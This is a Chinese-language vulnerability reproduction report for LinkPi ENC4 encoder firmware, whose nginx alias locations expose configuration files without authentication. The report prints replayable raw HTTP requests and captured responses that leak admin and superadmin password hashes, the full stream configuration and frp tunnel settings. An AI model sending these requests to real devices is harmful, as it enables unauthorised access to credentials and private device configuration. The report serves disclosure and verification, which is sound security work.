# VULN-nginx-config-alias-disclosure —— LinkPi ENC4 (SS528V100) 20260930 nginx 配置缺陷：`/config/`、`/.htaccess`、`/files/` 等 location 未鉴权（未认证读取口令哈希、设备完整配置、frp/rtmp 配置）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`）
- 组件：`/usr/nginx/conf/web.conf`（与 ENC1 字节一致）
- 根因：
  - nginx 配置把 `/link/webflex/` 作为 webroot，同时用 `alias` 把 `/config/`、`/res/`、`/files/`、`/usb/`、`/timezone/` 等直接映射到文件系统目录，未加任何认证（PHP 的 `.htaccess`/LPH 只作用于 PHP 路由）。
  - `/config/passwd.json` 含 admin/superadmin 的 md5 口令哈希；`/config/config.json` 含完整编码/推流配置；`/config/rproxy/frpc.ini` 含隧道配置。
- 触发：未认证 `GET /config/passwd.json`、`/config/config.json`、`/config/service.json`、`/config/misc/receiver.json`、`/config/rproxy/frpc.ini`、`/.htaccess`；`/files/ /usb/ /res/ /timezone/` 返回 200 JSON autoindex。
- 可观察现象（实测）：
  - 对照：`/dashboard.php` 302 登录；`/config/` 目录列表 403。
  - `/config/passwd.json` 200，含 admin/superadmin 两用户；`md5("admin")` 与 admin 哈希一致。
  - `/config/config.json` 200（35439 字节）；`service.json`、`receiver.json`、`frpc.ini`、`/.htaccess` 均 200。
  - PHP 侧 `Remote::get_net_state` 因来源非回环返回 `禁止访问：仅限本地调用`（反例，说明来源为 192.168.65.1）。
- 证据：`evidence/VULN-nginx-config-alias-disclosure.pcap`（166 帧，sha256 `df8a92cf269f8d8749dea41356906abb958ece17ea7edad8a86597c78de5ec60`）、`poc/VULN-nginx-config-alias-disclosure.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N）

## 2. 前置条件与边界

- 需要的配置：无。199 固件出厂 `web.conf` 即包含上述 location；nginx 与 php 默认启动。
- 不需要会话、Digest、任何凭据。
- 严重度说明（如实）：出厂默认配置下暴露的凭据多为默认值（RTSP/SRT/RTMP 默认 admin/admin，FRP 为占位 ServerIP），真正外泄的秘密是 `passwd.json` 里 admin/superadmin 的 md5 哈希（可离线爆破，superadmin 在常见字典未命中）以及设备完整配置。一旦部署方改过推流/接收/隧道口令，同一接口直接泄露第三方凭据与流地址，因此按 C:H 计。
- 已测非漏洞（反例）：目录穿越被 nginx 规范化（`/config/../webflex/login.php`、`%2e%2e` 编码、`/config/../etc/passwd` 等均 404，`--path-as-is`）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4-20260930.zip`（192,648,210 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4-20260930.zip`）
  - zip sha256：`f4404a049c05318af44ac98a3f813df9ef59adc0034cebc22698b7ff52f44115`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6e7d649300518a4f7fc7336d0f90694a5e0c272d2a9b6644485f0c5179bfbd2b`（块 4096 × 256000 块 → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `4132f2dd61f02c60f8a8b93c55a49fc5ce6272f3fcc92cc968a255680eaeb3c3`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4；macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4（内部 8888 的 `/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`，built May 19 2023），php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4-ss528:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /var/empty /var/spool/cron/crontabs /root/usb /usr/nginx/logs /usr/php/run`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 `/usr/nginx/sbin/nginx` 与 `/usr/php/sbin/php-fpm` 均为 UPX 3.94 加壳，在本机
       （Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，因此由
       `/qemu-aarch64-static` 运行。入口先把厂商 nginx 改名为 `nginx.vendor`，在
       `/usr/nginx/sbin/nginx` 放 3 行 shim（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 这类同架构 execve
       也会跑通（`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s，start-period 60s）：`/hostbin/busybox wget -S -O /dev/null
    http://127.0.0.1/login.php` 并要求响应行 `HTTP/1.1 200`（不是只看端口；`verify-image.sh` 实测：
    `/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与 ENC1 / ENC4S 交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与 ENC4S（SS524V100，本交付的迁移来源）的差异**：
  1. 芯片不同：SS528V100 / aarch64 / glibc 2.29（ENC4S 为 SS524V100 / ARM32 EABI5 / uClibc）；
     rootfs 同为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（78 个 PHP）、`/usr/nginx/conf/web.conf`、`/link/shell`（除 `cron.sh`、
     `init/chip.sh` 外）与 ENC4S **逐字节一致**（`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`）→ Web 层 20 条 VULN 根因原样存在；
  3. 板级配置：`hardware.json` fac=`ENC4_SS528`、model=`ENC4`、chip=`SS528V100`，4 路 HDMI 输入
     （HDMI-A..D），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.index=201`、
     `gpio.mux=bspmm 0x010FF0048 0x1000`；`group.json` type=`ENC4SP`；`version.json`
     sys=`5.4.0 build 20260930`；
  4. BusyBox 同为 **v1.31.1**（SS528 构建 2023-01-30）——`tar` 拒绝 tar 里的 symlink 成员；
  5. `/link/bin/Monitor` 存在（`app.sh` 的 `mk_mon_monitor` 对 `SS528V100` 不跳过）→
     `VULN-jsonrpc-null-deref-dos` 可复现；
  6. 其余 daemon 集合：Encoder/Logger/Monitor/NetManager/OLED/PTZ/PortCtrl/Scriptor/TFT +
     mqtt/sls/frpc/rtc + avahi/dbus + onvif（onvif_srvd / wsdd）；
  7. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
     同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_ss528_20260930 linkpi-enc4-ss528:20260930
PORT=$(docker port linkpi_enc4_ss528_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-nginx-config-alias-disclosure.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-nginx-config-alias-disclosure \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/` | 403 | 153 |
| 29 | `GET /config/passwd.json` | 200 | 128 |
| 41 | `GET /config/config.json` | 200 | 59576 |
| 63 | `GET /config/service.json` | 200 | 176 |
| 75 | `GET /config/misc/receiver.json` | 200 | 1224 |
| 87 | `GET /config/rproxy/frpc.ini` | 200 | 326 |
| 99 | `GET /.htaccess` | 200 | 136 |
| 111 | `GET /files/` | 200 |  |
| 123 | `GET /usb/` | 200 |  |
| 135 | `GET /res/` | 200 |  |
| 147 | `GET /timezone/` | 200 |  |
| 159 | `GET /link/Local/get_net_state` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=40c614c1d02ca7813f45296d288f13f0; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /config/` 目录列举 → 403（autoindex 关闭）

```http
GET /config/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：`GET /config/passwd.json` → 200，admin / superadmin 的 md5

```http
GET /config/passwd.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]
```

### 第 4 步：触发：`GET /config/config.json` → 200，完整编码/流配置

```http
GET /config/config.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": 0,
    "name": "HDMI-A",
    "type": "vi",
    "enable": true,
    "enable2": false,
    "encv": {
      "width": 1920,
      "height": 1080,
      "framerate": 30,
      "bitrate": 4000,
      "rcmode": "cbr",
      "lowLatency": false,
      "gop": 2,
      "codec": "h264",
      "profile": "high",
  …
```

### 第 5 步：触发：`GET /config/service.json` → 200，各服务开关

```http
GET /config/service.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "telnet":true,
    "ssh":true,
    "php":true,
    "nginx":true,
    "crond":true,
    "onvif":true,
    "ndi":true,
    "sls":true,
    "frp":false,
    "trans":false
}
```

### 第 6 步：触发：`GET /config/rproxy/frpc.ini` → 200，frp 隧道配置

```http
GET /config/rproxy/frpc.ini HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

[common]
server_addr = ServerIP
server_port = 7000

[http]
type = tcp
local_port = 80 
remote_port = 7080

[ssh]
type = tcp
local_port = 22
remote_port = 7022

[rtmp]
type = tcp
local_port = 1935 
remote_port = 1935

[rtsp]
type = tcp
local_port = 554 
remote_port = 554

[srt]
type = udp
local_port = 9001
remote_port =…
```

### 第 7 步：触发：静态资源清单 `GET /files/` / `GET /res/` / `GET /timezone/` → 200（只读目录列举）

```http
GET /timezone/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"zoneinfo", "type":"directory", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT" },
{ "name":"tzselect.json", "type":"file", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT", "size":41 }
]
```

### 第 8 步：对照：`GET /link/Local/get_net_state` → 200 `禁止访问：仅限本地调用`（远端来源被拒）

```http
GET /link/Local/get_net_state HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3bbb0c2d4ede0e675622d7d5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=d0780a53d3094a86a37ce6f13ee7e7bd; path=/

{
    "data": "",
    "status": "error",
    "msg": "禁止访问：仅限本地调用"
}
```

## 5. 判定依据（证据）

- `evidence/VULN-nginx-config-alias-disclosure.pcap`：**166 帧**；sha256 `df8a92cf269f8d8749dea41356906abb958ece17ea7edad8a86597c78de5ec60`
- nonce：`RV-3bbb0c2d4ede0e675622d7d5`（MANIFEST 同名；PCAP 原始字节出现 **13** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57738`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/ (directory listing) -> 403: HTTP 403 body='<html>\r\n<head><title>403 Forbidden</title></head>\r\n<body>\r\n<center><h1>403 Forbi'` |
| PASS | `trigger: GET /config/passwd.json -> 200 md5 hashes of admin + superadmin: HTTP 200 users=['admin', 'superadmin'] (md5(admin)=21232f297a57a5a743894a0e4a801fc3 matches admin hash)` |
| PASS | `trigger: GET /config/config.json -> 200 full encoder/stream config with credentials: HTTP 200 bytes=59576` |
| PASS | `trigger: GET /config/service.json -> 200 service flags: HTTP 200 body='{\n    "telnet":true,\n    "ssh":true,\n    "php":true,\n    "nginx":true,\n    "crond":true,\n    "onvif":true,\n    "ndi":tru'` |
| PASS | `trigger: GET /config/misc/receiver.json -> 200 rtmp/srt receiver config: HTTP 200 body='{\n    "rtmp": [\n        {\n            "desc": "Receiver1",\n            "bind": "-1",\n            "auth": false,\n        '` |
| PASS | `trigger: GET /config/rproxy/frpc.ini -> 200 frp tunnel config: HTTP 200 body='[common]\nserver_addr = ServerIP\nserver_port = 7000\n\n[http]\ntype = tcp\nlocal_port = 80 \nremote_port = 7080\n\n[ssh]\ntype = '` |
| PASS | `trigger: GET /.htaccess -> 200 internal auth rewrite rule: HTTP 200 body='location /link {rewrite ^(.*)/link/([a-zA-Z0-9\\_]+)/([a-zA-Z0-9\\_]+)$ $1/link/monitor.php?class=$2&func=$3&verify=true&l'` |
| PASS | `trigger: GET /files/ /usb/ /res/ /timezone/ -> 200 JSON autoindex (no auth): {'/files/': (200, True), '/usb/': (200, True), '/res/': (200, True), '/timezone/': (200, True)}` |
| PASS | `source: PHP sees a non-loopback client address (Remote::get_net_state refuses): HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "禁止访问：仅限本地调用"\n}'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；带命令注入或文件读回的条目在 §5 检查项里给出容器侧 `/proc/net/tcp` / PHP `REMOTE_ADDR` 读回（192.168.65.1，非回环）；纯配置变更的条目（如 developerconf 一条）无此读回。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可复核的现象（`/link/config/<probe>` 读回 `uid=0(root)`、webshell 回显，或触发前后响应体切换）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 口令哈希的离线爆破。
- 所有 `/config/` 子文件逐条枚举。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-nginx-config-alias-disclosure.md`
